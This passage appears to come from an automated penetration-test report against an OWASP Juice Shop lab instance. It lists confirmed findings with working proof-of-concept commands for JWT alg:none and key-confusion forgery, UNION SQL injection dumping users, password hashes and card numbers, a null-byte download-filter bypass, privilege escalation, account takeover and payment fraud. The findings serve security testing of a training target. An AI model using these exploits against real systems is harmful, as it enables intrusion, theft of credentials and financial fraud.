p=b(json.dumps({'data':{'id':1,'email':'admin@juice-sh.op','role':'admin'},'bid':1,'iat':int(time.time())},separators=(',',':')).encode())
s=b(hmac.new(open('jwt.pub','rb').read(),f'{h}.{p}'.encode(),hashlib.sha256).digest())
print(f'{h}.{p}.{s}')
PY
T=$(cat forged.txt)
curl -s -H "Authorization: Bearer $T" http://juice:3000/api/Users/1                          # 200 {"id":1,"email":"admin@juice-sh.op","role":"admin"}
curl -s -H "Authorization: Bearer $T" http://juice:3000/rest/user/authentication-details     # 200 full user list (admin identity accepted)
curl -s -H "Authorization: Bearer $T" http://juice:3000/rest/basket/1                        # 200 basket of user 1
# controls: no header -> 401 "No Authorization header was found"; HS256 with wrong secret -> 401 "invalid signature"
# HS384/HS512 signed with the same public key are also accepted (200) -> algorithm list not pinned

# 3) app-side confirmation: token for rsa_lord@juice-sh.op (same key-confusion) flips the built-in challenge
curl -s http://juice:3000/api/Challenges | jq '.data[]|select(.key=="jwtForgedChallenge")|{name,solved}'   # "Forged Signed JWT": solved=false before, solved=true after (25 -> 26 solved)
```

### #458 — Mass disclosure of every user's password-recovery answer hash via under-authorized GET /api/SecurityAnswers

- **Severity:** high
- **State:** confirmed
- **From intent:** Report and exploit the under-authorized data exposure at GET http://juice:3000/api/SecurityAnswers (fact 437 shows it returns every user's SHA256-hashed password-recovery answer to any accepted token, including a forged customer-role alg:none token — a mass disclosure not yet captured in finding 402), then attempt OFFLINE cracking of those unsalted SHA256 answer hashes to recover plaintext security answers and feed them into the plaintext-answer-required /rest/user/reset-password flow (fact 433) to achieve account takeover of seeded users — a mechanism distinct from the online brute-force intent (411) and from the PUT /api/Users password-reset path (finding 434).

GET http://juice:3000/api/SecurityAnswers requires no administrative authorization: any token the middleware accepts — including a forged unsigned {alg:none} token claiming role=customer (id=2, email=e@x) — returns HTTP 200 with the complete set of every user's stored security answer hash. The response contains 22 records of the form {UserId, SecurityQuestionId, id, answer, createdAt, updatedAt}, e.g. UserId 1 (admin@juice-sh.op) SecurityQuestionId 2 (Mother's maiden name?) answer db8b1e81c9a3e9ed03ae162f3197209977bc68c5b095c6ed4d163baa653f48a0, and UserId 2..24 similarly. This is a bulk disclosure of the entire credential-recovery secret set for the whole user base, not a single-record IDOR, and it is reachable by an attacker with no credentials at all (the alg:none forgery root cause is filed elsewhere). GET /api/SecurityAnswers with a genuine RS256 token is rejected with 401 "UnauthorizedError: error:1E08010C:DECODER routines::unsupported", so the broken verification path actually makes the forged token MORE powerful than a legitimate one here. The disclosure is a prerequisite for offline answer cracking (see related fact); the cracking itself did not succeed in this run.

**PoC:**

```
TOK="eyJ0eXAiOiAiSldUIiwgImFsZyI6ICJub25lIn0.eyJkYXRhIjogeyJpZCI6IDIsICJlbWFpbCI6ICJlQHgiLCAicm9sZSI6ICJjdXN0b21lciIsICJpc0FjdGl2ZSI6IHRydWV9LCAiYmlkIjogMiwgImlhdCI6IDE3OTMwMzIwMDB9."
curl -s http://juice:3000/api/SecurityAnswers -H "Authorization: Bearer $TOK"
-> HTTP 200, 4400 bytes, {"status":"success","data":[{"UserId":1,"SecurityQuestionId":2,"id":1,"answer":"db8b1e81c9a3e9ed03ae162f3197209977bc68c5b095c6ed4d163baa653f48a0",...},...]}  (22 records)
```

### #452 — Soft-deleted "Christmas Super-Surprise-Box (2014 Edition)" product resurrected via UNION SQLi and successfully ordered through basket/checkout (product-access / business-logic flaw)

- **Severity:** medium
- **State:** confirmed
- **From intent:** Resurrect the deleted/hidden "Christmas Special 2014" product and any soft-deleted (deletedAt) catalog rows by using the confirmed UNION SQL injection in http://juice:3000/rest/products/search?q= to reveal their ids/details, then attempt to view and order them via basket and /rest/basket/:id/checkout to prove the product-access/business-logic vulnerability ("Christmas Special"/"Forgotten Sales Backup") — a chain distinct from the already-exhausted coupon testing.

The catalog soft-delete flag (deletedAt) is not enforced outside the product listing/search/detail endpoints. Products that have been deleted are excluded from GET /api/Products (48 rows returned, id 10 absent), GET /api/Products/10 returns 404, and unauthenticated search for "Christmas" returns an empty set — yet the same deleted rows are fully readable via the UNION SQL injection in GET /rest/products/search?q=, and a deleted product can be added to a basket and checked out as if it were live inventory. This is the "Christmas Special" / product-resurrection business-logic flaw.

Impact: an authenticated (here admin, but any user with a basket) attacker can discover and purchase products the shop has removed from sale (e.g. discontinued/seasonal/recalled items), including items with stale/undefined image references ("undefined.jpg") and possibly stale pricing. The order is persisted and charged (price 29.99). It also proves the SQL injection continues to be a full data-exfiltration primitive against soft-deleted data.

Affected resources:
- GET http://juice:3000/rest/products/search?q= (UNION SQLi, 10 columns)
- POST http://juice:3000/api/BasketItems (no deletedAt validation)
- GET http://juice:3000/rest/basket/1 (returns deleted product)
- POST http://juice:3000/rest/basket/1/checkout (no deletedAt validation)
- GET http://juice:3000/rest/order-history (confirms persisted order)

Fix: enforce deletedAt IS NULL on BasketItems creation and checkout (and any product fetch), and parameterize/whitelist the search query to eliminate the SQL injection.

**PoC:**

```
See work_431/poc_christmas.sh. Steps:
1) UNION SQLi reveals deleted rows:
   curl -s -G http://juice:3000/rest/products/search --data-urlencode "q=zzz')) UNION SELECT id,name,description,price,deluxePrice,image,1,createdAt,updatedAt,deletedAt FROM Products WHERE deletedAt IS NOT NULL--"
   -> 10 soft-deleted rows incl. id=10 "Christmas Super-Surprise-Box (2014 Edition)" del=2026-10-26 16:13:31.535 +00:00
2) Confirm hidden: GET /api/Products/10 -> 404; GET /api/Products (has id 10? False).
3) Login admin: POST /rest/user/login {"email":"admin@juice-sh.op","password":"admin123"} -> URL:http://juice:3000 JWT, bid=1.
4) Add deleted product to basket: POST /api/BasketItems {"ProductId":10,"BasketId":1,"quantity":1} -> 200 {"status":"success","data":{"id":11,"ProductId":10,"BasketId":1,"quantity":1}}
5) Checkout: POST /rest/basket/1/checkout -d '{}' -> 200 {"orderConfirmation":"5267-a2f86ea3e97fb098"}
6) Verify purchase persisted: GET /rest/order-history -> orderId 5267-a2f86ea3e97fb098 totalPrice 51.93 with {"id":10,"name":"Christmas Super-Surprise-Box (2014 Edition)","quantity":1,"price":29.99,"total":29.99}
7) /api/Challenges -> christmasSpecialChallenge solved=True (baseline solved=False).
```

### #439 — Weak hardcoded textbook RSA (per-character, unpadded) on /ftp lets anyone decrypt the confidential announcement without a key

- **Severity:** medium
- **State:** confirmed
- **From intent:** Analyze the downloadable crypto artefacts on http://juice:3000/ftp — decompile encrypt.pyc to recover any hardcoded/predictable encryption key or weak algorithm, then decrypt announcement_encrypted.md to prove a cryptographic-failure (hardcoded key/weak crypto) vulnerability, and decode the eastere.gg base64 blob to resolve the hidden asset path — a crypto-weakness class none of the current intents examine.

The "confidential" document http://juice:3000/ftp/announcement_encrypted.md (369 KB / 1194 ciphertext lines, downloadable unauthenticated via the /ftp %2500.md filter bypass) is protected only by a hardcoded, unpadded, deterministic textbook-RSA scheme whose implementation ships alongside it at /ftp/encrypt.pyc (573 B Python 2.7 bytecode). Decompiling the bytecode with uncompyle6 recovers the complete source and its hardcoded parameters:

  N = 145906768007583323230186939349070635292401872375357164399581871019873438799005358938369571402670149802121818086292467422828157022922076746906543401224889672472407926969987100581290103199317858753663710862357656510507883714297115637342788911463535102712032765166518411726859837988672111837205085526346618740053L
  e = 65537
  for char in open('announcement.md','r').read():
      open('announcement_encrypted.md','w').write(str(pow(ord(char), e, N)) + '\n')   # per character!

Because encryption is applied per character with no padding/salt, every plaintext symbol maps deterministically to one ciphertext value: the 1194-line ciphertext contains only 43 distinct integers (the space character alone appears 194 times). This reduces the "encryption" to a monoalphabetic substitution over a 43-character alphabet and makes the private key unnecessary: encrypting all 256 possible byte values with the public N/e reproduced from the .pyc yields a complete ciphertext->plaintext codebook and decrypts the whole file with zero unknowns. The recovered plaintext reads "Major Announcement: / Token Sale - Initial Coin Offering / Lorem ipsum ... / Give us all your money. ... URL: /#/tokensale-ico-ea".

The same /ftp directory also exposes a second obfuscation flaw: /ftp/eastere.gg embeds base64 L2d1ci9xcmlmL25lci9mYi9zaGFhbC9ndXJsL3V2cS9uYS9ybmZncmUvcnR0L2p2Z3V2YS9ndXIvcm5mZ3JlL3J0dA== which base64-decodes to "/gur/qrif/ner/fb/shaal/gurl/uvq/na/rnfgre/rtt/jvguva/gur/rnfgre/rtt"; a ROT13 shift reveals the hidden path /the/devs/are/so/funny/they/hid/an/easter/egg/within/the/easter/egg, which serves an unauthenticated "Welcome to Planet Orangeuze" three.js page (HTTP 200, 5826 B) that pulls nine files from the /assets/private/ directory. /api/Challenges records easterEggLevelOneChallenge and easterEggLevelTwoChallenge as solved as a result.

Impact: confidentiality of a document the application itself marks confidential is destroyed for any unauthenticated visitor; the scheme also leaks the plaintext alphabet/length and permits trivially offline plaintext verification (no key management, no integrity). Remediation: use a vetted AEAD construction (e.g. AES-GCM via libsodium/cryptography) with a unique nonce per message and a key that is never distributed with the ciphertext, and padding to hide the message space.

**PoC:**

```
# 1. fetch artefacts (unauthenticated, /ftp filter bypass)
curl -s -o encrypt.pyc 'http://juice:3000/ftp/encrypt.pyc%2500.md'
curl -s -o announcement_encrypted.md 'http://juice:3000/ftp/announcement_encrypted.md%2500.md'
# 2. recover hardcoded key parameters / algorithm
uncompyle6 encrypt.pyc    # -> N = 1459...053L ; e = 65537 ; write(str(pow(ord(char), e, N)) + '\n')
# 3. decrypt with NO private key (codebook over 256 byte values)
python3 - <<'EOF'
N = 145906768007583323230186939349070635292401872375357164399581871019873438799005358938369571402670149802121818086292467422828157022922076746906543401224889672472407926969987100581290103199317858753663710862357656510507883714297115637342788911463535102712032765166518411726859837988672111837205085526346618740053
e = 65537
vals = [int(l) for l in open('announcement_encrypted.md') if l.strip()]
book = {pow(m, e, N): m for m in range(256)}
print(bytes(book[v] for v in vals).decode())   # -> Major Announcement: ... URL: /#/tokensale-ico-ea
EOF
# 4. hidden asset from eastere.gg
curl -s 'http://juice:3000/ftp/eastere.gg%2500.md' | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d | tr 'A-Za-z' 'N-ZA-Mn-za-m'
# -> /the/devs/are/so/funny/they/hid/an/easter/egg/within/the/easter/egg  (HTTP 200, "Welcome to Planet Orangeuze")
```

### #436 — Unrestricted wallet balance top-up: PUT /rest/wallet/balance credits any client-supplied amount without payment validation

- **Severity:** high
- **State:** confirmed
- **From intent:** Use the self-registered admin account obtained via mass assignment (fact 400, role=admin) against http://juice:3000 to probe privileged functionality for NEW vulnerabilities — attempting password reset/change of other users (account takeover), modifying roles/users via PUT /api/Users/:id (IDOR on privileged writes), wallet/balance manipulation, and access to admin-only data — to prove privilege-escalation and account-takeover impact beyond the already-reported mass assignment.

PUT /rest/wallet/balance blindly adds the client-supplied "balance" value to the caller's wallet and only requires any paymentId; the referenced card is never charged or validated. The front-end (main.js) sends {balance: totalPrice, paymentId: paymentId}. Amounts are unbounded and negatives are accepted, so a self-registered customer can credit unlimited store currency (and drive the balance down), enabling free checkout of any order.

**PoC:**

```
# login evil391@test.local / Passw0rd!391 (mass-assigned admin), get real JWT $TOKEN
curl -s -X POST http://juice:3000/api/Cards -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"fullName":"Evil391","cardNum":"4000000000000002","expMonth":12,"expYear":2098}'   # 201, id=8, never charged
curl -s http://juice:3000/rest/wallet/balance -H "Authorization: Bearer $TOKEN"                                   # {"status":"success","data":0}
curl -s -X PUT http://juice:3000/rest/wallet/balance -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"balance":888888,"paymentId":8}'   # 200 {"data":888888}
curl -s http://juice:3000/rest/wallet/balance -H "Authorization: Bearer $TOKEN"                                   # {"data":888888}
curl -s -X PUT http://juice:3000/rest/wallet/balance -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"balance":-50000,"paymentId":8}'   # 200 {"data":-50000}; balance moves to 838889
```

### #435 — Privilege escalation: PUT /api/Users/:id accepts arbitrary "role" (customer promoted to admin)

- **Severity:** high
- **State:** confirmed
- **From intent:** Use the self-registered admin account obtained via mass assignment (fact 400, role=admin) against http://juice:3000 to probe privileged functionality for NEW vulnerabilities — attempting password reset/change of other users (account takeover), modifying roles/users via PUT /api/Users/:id (IDOR on privileged writes), wallet/balance manipulation, and access to admin-only data — to prove privilege-escalation and account-takeover impact beyond the already-reported mass assignment.

Mass assignment on the Users update endpoint: sending {"role":"admin"} for an existing customer account returns HTTP 200 with role=admin, without any admin authorization of the caller and without validating the role against the caller's own role. Combined with the id 26 admin-registration, this means role changes for any account are unauthenticated-by-role.

**PoC:**

```
curl -s -X PUT http://juice:3000/api/Users/25 -H "Authorization: Bearer <alg:none role=admin token>" -H 'Content-Type: application/json' -d '{"role":"admin"}'
# -> HTTP 200 {"status":"success","data":{"id":25,"email":"mike391@test.local","role":"admin",...}}
curl -s http://juice:3000/api/Users/25 -H "Authorization: Bearer $REAL_TOKEN" -> "role":"admin"
```

### #434 — Account takeover: PUT /api/Users/:id lets any authenticated (even customer-role) caller reset any user's password

- **Severity:** critical
- **State:** confirmed
- **From intent:** Use the self-registered admin account obtained via mass assignment (fact 400, role=admin) against http://juice:3000 to probe privileged functionality for NEW vulnerabilities — attempting password reset/change of other users (account takeover), modifying roles/users via PUT /api/Users/:id (IDOR on privileged writes), wallet/balance manipulation, and access to admin-only data — to prove privilege-escalation and account-takeover impact beyond the already-reported mass assignment.

The Users update endpoint performs no authorization check on the target id or on role. A caller holding a token accepted by the middleware (a forged unsigned {"alg":"none"} token works, and its claims are not checked against the record) can PUT an arbitrary new password to any user id and then log in as that user. Verified takeover of basil@juice-sh.op (id 24) and uvogin@juice-sh.op (id 16), the latter using a token whose payload declared role=customer/id=2, proving no admin requirement either. Impact: full compromise of every account, including admins, from a self-registered low-privilege account.

**PoC:**

```
TOKEN=$(python3 -c "import base64,json;b=lambda o:base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b'=').decode();print(b({'typ':'JWT','alg':'none'})+'.'+b({'data':{'id':2,'email':'e@x','role':'customer','isActive':True},'bid':2})+'.')")
curl -s -X PUT http://juice:3000/api/Users/16 -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"password":"CustTest!410"}'   # -> HTTP 200 {"id":16,"email":"uvogin@juice-sh.op",...}
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"uvogin@juice-sh.op","password":"CustTest!410"}'  # -> HTTP 200 with valid JWT
# also: PUT /api/Users/24 {"password":"Pwned!410"} -> 200; login basil@juice-sh.op/Pwned!410 -> 200 bid=9
```

### #424 — Unrestricted file upload on POST /file-upload: extension denylist bypass and arbitrary file types accepted

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test unrestricted file upload and XML parsing on http://juice:3000 by exercising upload endpoints (e.g., /file-upload, complaint, profile photo) for content-type/extension bypass, path traversal, stored SVG/HTML XSS, and XXE via crafted XML payloads.

The complaint upload endpoint POST http://juice:3000/file-upload (bearer-authenticated, multer based) does not validate file content or MIME type. Its only control is a filename-extension denylist that rejects .xml/.yaml/.yml with HTTP 410 "B2B customer complaints via file upload have been deprecated for security reasons". Any other extension is accepted with 204 and stored, including .exe, .html, .svg, .json, .md, .txt and no-extension files, regardless of the Content-Type header (application/pdf, text/plain, application/xml transmitted with a .pdf filename is accepted). Server-side XML/YAML parsing is therefore not reachable through the intended extensions, so XXE was not triggered; the impact is stored arbitrary file type/content upload (stored HTML/SVG XSS is possible if files are served from the app origin — the endpoint returns no path, so the served location could not be confirmed) plus verbose error disclosure: oversized files return HTTP 500 with a full Express stack-trace page "MulterError: File too large" revealing "OWASP Juice Shop (Express ^4.22.1)".

**PoC:**

```
TOKEN=$(curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"admin@juice-sh.op","password":"admin123"}' | python3 -c "import json,sys;print(json.load(sys.stdin)['authentication']['token'])")
# arbitrary content accepted under non-blocked extensions:
for f in probe.exe probe.html probe.svg noext probe.txt; do curl -s -o /dev/null -w "$f %{http_code}\n" -X POST http://juice:3000/file-upload -H "Authorization: Bearer $TOKEN" -F "file=@t.txt;filename=$f;type=text/plain"; done
# -> probe.exe 204, probe.html 204, probe.svg 204, noext 204, probe.txt 204
# MIME/extension mismatch accepted (XML body uploaded as PDF):
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://juice:3000/file-upload -H "Authorization: Bearer $TOKEN" -F "file=@xxe1.xml;filename=xxe.pdf;type=application/xml"
# -> 204
# blocked extensions:
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://juice:3000/file-upload -H "Authorization: Bearer $TOKEN" -F "file=@benign.xml;filename=probe.xml;type=text/plain"
# -> 410 "B2B customer complaints via file upload have been deprecated for security reasons"
# size limit / verbose error:
python3 -c "open('big.pdf','wb').write(b'%PDF-1.4\n'+b'A'*200000)"
curl -s -X POST http://juice:3000/file-upload -H "Authorization: Bearer $TOKEN" -F "file=@big.pdf;type=application/pdf" | grep -o '<title>.*</title>'
# -> HTTP/1.1 500, <title>MulterError: File too large</title> ... <h1>OWASP Juice Shop (Express ^4.22.1)</h1>
```

### #423 — Deluxe membership upgrade without payment: POST /rest/deluxe-membership with an empty paymentMode grants role=deluxe for free

- **Severity:** high
- **State:** confirmed
- **From intent:** Test business logic flaws on http://juice:3000 by manipulating basket quantities (negative/overflow values), tampering with order totals/prices, abusing coupons/gift cards, and replaying checkout/order requests to obtain unauthorized discounts or goods.

The deluxe-membership upgrade endpoint (POST /rest/deluxe-membership, cost 49 EUR) validates payment only when paymentMode is a recognized value: paymentMode="wallet" -> 400 "Insuffienct funds in Wallet" (wallet balance 0), paymentMode="card" -> 400 "Invalid Card", paymentMode="bitcoin" -> 400 generic error. Supplying an EMPTY paymentMode ("") skips the payment check entirely and upgrades the account: HTTP 200 with confirmation "Congratulations! You are now a deluxe member!" and a new JWT whose data.role is now "deluxe" plus a fresh deluxeToken. Verified twice (users 27 and 28, both freshly registered with wallet balance 0 and no stored card): /api/Users/<id> confirms role "deluxe" and a non-empty deluxeToken while /rest/wallet/balance stays 0, i.e. nothing was ever paid. Deluxe status gives access to deluxe pricing (deluxePrice on every product, e.g. Apple Juice 0.99 instead of 1.99) and deluxe-only functionality, so this is paid-tier fraud. Separately observed (not the root cause here): the wallet itself can be credited via negative basket quantities (finding #419), and the earlier 49 EUR debit from the demo account came from that synthetic balance.

**PoC:**

```
# 1) register a fresh customer with no cards and an empty wallet
curl -s -X POST http://juice:3000/api/Users -H 'Content-Type: application/json' -d '{"email":"bl398b@test.local","password":"Passw0rd!","passwordRepeat":"Passw0rd!","securityQuestion":{"id":1},"securityAnswer":"x"}'
# -> 201, user id 28

TOK=$(curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"bl398b@test.local","password":"Passw0rd!"}' | python3 -c 'import json,sys;print(json.load(sys.stdin)["authentication"]["token"])')

curl -s http://juice:3000/rest/wallet/balance -H "Authorization: Bearer $TOK"   # -> {"data":0}

# 2) upgrade with a legit payment mode -> rejected
curl -s -X POST http://juice:3000/rest/deluxe-membership -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d '{"paymentMode":"wallet","paymentId":""}'
# -> 400 {"error":"Insuffienct funds in Wallet"}

# 3) upgrade with an EMPTY payment mode -> free deluxe
curl -s -X POST http://juice:3000/rest/deluxe-membership -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d '{"paymentMode":"","paymentId":""}'
# -> 200 {"status":"success","data":{"confirmation":"Congratulations! You are now a deluxe member!","token":"<JWT with data.role=deluxe, data.deluxeToken=...>"}}

# 4) state persisted, still zero balance
curl -s http://juice:3000/rest/wallet/balance -H "Authorization: Bearer $TOK"   # -> {"data":0}
curl -s http://juice:3000/api/Users/28 -H "Authorization: Bearer $ADMIN_TOKEN"  # -> "role":"deluxe","deluxeToken":"2f0782b4..."
```

### #419 — Negative basket quantity accepted, producing a negative order total and crediting the user's wallet (financial gain / free goods)

- **Severity:** high
- **State:** confirmed
- **From intent:** Test business logic flaws on http://juice:3000 by manipulating basket quantities (negative/overflow values), tampering with order totals/prices, abusing coupons/gift cards, and replaying checkout/order requests to obtain unauthorized discounts or goods.

The basket-item API accepts arbitrary negative quantities and the checkout/order pipeline does no server-side validation of quantity or of the resulting total. Adding an item with quantity -100 (and later -1) succeeds with HTTP 200, and POST /rest/basket/{id}/checkout with paymentId=wallet completes the order with totalPrice = -199 (1.99 * -100). Instead of rejecting the order, the wallet-balance logic subtracts a negative total, so the attacker's wallet was credited: balance went from 200 to 399 immediately after checkout. The order history then shows totalPrice:-199, proving the negative total is persisted. This lets any authenticated user mint unlimited store credit and then buy real goods with it ("payback"). Quantity 0 is also accepted (free line item). Huge quantities are rejected by a stock check (400 "We are out of stock!"), so the flaw is specifically the missing sign/lower-bound validation.

**PoC:**

```
TOKEN from POST /rest/user/login {"email":"demo","password":"demo"}

# 1. add an item and set a negative quantity
curl -s -X POST http://juice:3000/api/BasketItems -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d '{"ProductId":1,"BasketId":7,"quantity":-1}'
# -> 200 {"id":9,"ProductId":1,"BasketId":7,"quantity":-1,...}
curl -s -X PUT http://juice:3000/api/BasketItems/9 -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d '{"quantity":-100}'
# -> 200 {"quantity":-100,...}

# 2. wallet balance before checkout
curl -s http://juice:3000/rest/wallet/balance -H "Authorization: Bearer $TOK"
# -> {"status":"success","data":200}

# 3. checkout with wallet payment
curl -s -X POST http://juice:3000/rest/basket/7/checkout -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' -d '{"orderDetails":{"paymentId":"wallet","addressId":1}}'
# -> 200 {"orderConfirmation":"fe01-78e9dcce961d94eb"}

# 4. wallet balance after checkout -> credited
curl -s http://juice:3000/rest/wallet/balance -H "Authorization: Bearer $TOK"
# -> {"status":"success","data":399}

# 5. persisted negative total in order history
curl -s http://juice:3000/rest/order-history -H "Authorization: Bearer $TOK"
# -> {"orderId":"fe01-78e9dcce961d94eb","paymentId":"wallet","totalPrice":-199,"products":[{"quantity":-100,"name":"Apple Juice (1000ml)","price":1.99,"total":-199}]}
```

### #418 — UNION-based SQL injection in product search dumps entire database and enables account takeover

- **Severity:** critical
- **State:** confirmed
- **From intent:** Exploit the confirmed SQL injection in http://juice:3000/rest/products/search?q= to exfiltrate database contents (starting with the Users table: emails and password hashes, then other schemas) using UNION/boolean techniques, to prove full impact and obtain credentials for follow-on account-takeover.

The 'q' parameter of GET /rest/products/search is concatenated into a SQLite query and returns query results directly to the client, allowing full UNION-based data exfiltration. The entire database (22 tables) was extracted: all Users emails + MD5 password hashes, security Q&A, credit-card PANs, home addresses, wallet balances, deluxe tokens, a TOTP secret, and a leaked crypto wallet seed phrase. Cracked hashes (admin:admin123, demo:demo) authenticate successfully, proving account takeover. Backend: SQLite 3.44.2, 10-column result set; payload needs closing `')) ... --`.

**PoC:**

```
# Dump user credentials
curl -s 'http://juice:3000/rest/products/search?q=banana%27%29%29%20UNION%20SELECT%20id,email,password,1,1,1,1,1,1,1%20FROM%20Users--'
# -> {"status":"success","data":[{"id":1,"name":"admin@juice-sh.op","description":"0192023a7bbd73250516f069df18b500",...}, ...]}

# Dump credit cards
curl -s 'http://juice:3000/rest/products/search?q=banana%27%29%29%20UNION%20SELECT%201,UserId,fullName,cardNum,expMonth,expYear,id,1,1,1%20FROM%20Cards--'
# -> Administrator 4024007105648108 exp 4/2086, etc.

# Dump schema
curl -s 'http://juice:3000/rest/products/search?q=banana%27%29%29%20UNION%20SELECT%201,name,substr(sql,1,100),1,1,1,1,1,1,1%20FROM%20sqlite_master%20WHERE%20type=%27table%27--'

# Account takeover with recovered hash (admin MD5 = admin123)
curl -s -X POST http://juice:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"admin@juice-sh.op","password":"admin123"}'
# -> 200 with admin JWT
```

### #416 — Unrestricted file download / path-filter bypass on /ftp (poison-null-byte) exposing backups, coupon codes, KeePass vault and compiled source

- **Severity:** high
- **State:** confirmed
- **From intent:** Test information disclosure and security misconfiguration on http://juice:3000 by checking /ftp, /api-docs, source maps, backup/metrics/log files, exposed security questions (/rest/user/security-question), and verbose error leakage.

http://juice:3000/ftp is an unauthenticated browsable directory (serve-index). A file-type filter ("Only .md and .pdf files are allowed!") blocks sensitive extensions such as .bak/.pyc/.kdbx/.yml, but appending an URL-encoded null byte plus a permitted extension (%2500.md) bypasses the check and returns the raw file with HTTP 200 application/octet-stream. Unauthenticated attacker obtains: coupons_2013.md.bak (valid coupon codes e.g. n<MibgC7sn / l}6D$gC7ss), package.json.bak (full dependency inventory: express-jwt 0.1.3, jsonwebtoken ~8, sequelize ~4, sanitize-html 1.4.2, js-yaml 3.10), package-lock.json.bak (750 KB), suspicious_errors.yml (SIEM detection rules that map exactly which tampering errors to attempt), encrypt.pyc (compiled Python source of the crypto routine), eastere.gg (easter-egg text containing a base64-encoded hidden asset path), incident-support.kdbx (3246-byte valid KeePass KDBX 3.0 credential vault, magic bytes 03 D9 A2 9A), plus acquisitions.md ("confidential") and legal.md.

**PoC:**

```
1) Listing (no auth): curl -s http://juice:3000/ftp -> 200, links to ftp/package.json.bak, ftp/coupons_2013.md.bak, ftp/incident-support.kdbx, ftp/suspicious_errors.yml, ...
2) Filter enforced directly: curl -s -o /dev/null -w '%{http_code}' http://juice:3000/ftp/package.json.bak -> 403 "Error: Only .md and .pdf files are allowed!"
3) Bypass: curl -s "http://juice:3000/ftp/package.json.bak%2500.md" -> 200, 4263 bytes: {"name":"juice-shop","version":"6.2.0-SNAPSHOT",...,"express-jwt":"0.1.3","jsonwebtoken":"~8","sequelize":"~4"}
4) curl -s "http://juice:3000/ftp/coupons_2013.md.bak%2500.md" -> 200 131 B coupon codes (n<MibgC7sn ... l}6D$gC7ss)
5) curl -s "http://juice:3000/ftp/incident-support.kdbx%2500.md" -o vault.kdbx -> 200, 3246 B, first bytes 03 d9 a2 9a 67 fb 4b b5 (KDBX 3.0 KeePass header)
```

### #406 — JWT "alg:none" signature bypass — forged unsigned tokens accepted

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test authentication and JWT handling at http://juice:3000 by probing /rest/user/login for SQL-injection auth bypass and weak/default admin credentials, then assess session JWT for forgery (alg:none, RS256/HS256 confusion, weak secret) and injectable token claims.

The application accepts JSON Web Tokens with the "alg":"none" header, meaning no signature is required. An attacker can craft an unsigned token containing any claims (including role=admin) and the server trusts it. Confirmed by forging an unsigned token (empty third segment) from a captured payload: the forged token returned HTTP 200 with the full user list from the admin-only /api/Users and the full basket contents from /rest/basket/1, while the same endpoints returned HTTP 401 ("No Authorization header was found") without a token and HTTP 401 ("invalid signature") with an HS256-forged token. The forged token is also reflected back in a Set-Cookie: token=... response header. Because payload claims are attacker-controlled and unsigned, any identity/role can be impersonated.

**PoC:**

```
Forged unsigned JWT (alg:none), signature deliberately empty:

Header:  {"typ":"JWT","alg":"none"}  -> eyJ0eXAiOiJKV1QiLCJhbGciOiJub25lIn0
Payload: (any claims, e.g. data.id=1,data.role=admin) -> eyJkYXRhIjp7ImlkIjoxLCJ1c2VybmFtZSI6IiIsImVtYWlsIjoiYWRtaW5AanVpY2Utc2gub3AiLCJyb2xlIjoiYWRtaW4iLC4uLn19
Signature: (none)

Token = <header>.<payload>.

GET /api/Users HTTP/1.1
Host: juice:3000
Authorization: Bearer <header>.<payload>.
=> HTTP/1.1 200 OK, {"status":"success","data":[...full users...]}

GET /rest/basket/1 HTTP/1.1
Authorization: Bearer <header>.<payload>.
=> HTTP/1.1 200 OK, {"status":"success","data":{"id":1,...}}

Control requests:
- GET /api/Users with no Authorization => 401 "No Authorization header was found"
- GET /api/Users with HS256 token signed using the exposed RSA public key => 401 "invalid signature"
```

### #404 — Mass assignment: self-registration with role=admin grants administrative privileges

- **Severity:** critical
- **State:** confirmed
- **From intent:** Test broken access control on http://juice:3000 by attempting IDOR/enumeration against /rest/basket/:id, /api/Users, /rest/user/:id, order history, and admin-only endpoints to access or manipulate other users' data without authorization.

POST /api/Users honors a client-supplied 'role' field during registration, allowing an unauthenticated attacker to create an account with the admin role. Newly created user id=26 evil391@test.local was returned with role 'admin'.

**PoC:**

```
curl -s -X POST http://juice:3000/api/Users -H 'Content-Type: application/json' -d '{"email":"evil391@test.local","password":"Passw0rd!391","passwordRepeat":"Passw0rd!391","role":"admin"}'
-> HTTP 201 {"status":"success","data":{"id":26,"email":"evil391@test.local","role":"admin",...}}
```

### #403 — IDOR: customer can modify another user's basket item via PUT /api/BasketItems/:id

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test broken access control on http://juice:3000 by attempting IDOR/enumeration against /rest/basket/:id, /api/Users, /rest/user/:id, order history, and admin-only endpoints to access or manipulate other users' data without authorization.

The BasketItem update endpoint does not check that the item belongs to the caller's basket. Customer (bid=6) updated BasketItem id=1 which belongs to basket 1 (admin, UserId=1), changing its quantity. (Ownership is enforced on POST /api/BasketItems, which returned 401 'Invalid BasketId', but not on PUT.)

**PoC:**

```
curl -s -X PUT http://juice:3000/api/BasketItems/1 -H "Authorization: Bearer $CUSTOMER_TOKEN" -H 'Content-Type: application/json' -d '{"quantity":4}'
-> HTTP 200 {"status":"success","data":{"ProductId":1,"BasketId":1,"id":1,"quantity":4,...}}
GET /rest/basket/1 now shows item id=1 quantity=4 (basket 1 belongs to admin).
```

### #402 — Broken access control: admin-only endpoints (/api/Users, /api/Complaints, /rest/admin/application-configuration) accessible to normal customers

- **Severity:** high
- **State:** confirmed
- **From intent:** Test broken access control on http://juice:3000 by attempting IDOR/enumeration against /rest/basket/:id, /api/Users, /rest/user/:id, order history, and admin-only endpoints to access or manipulate other users' data without authorization.

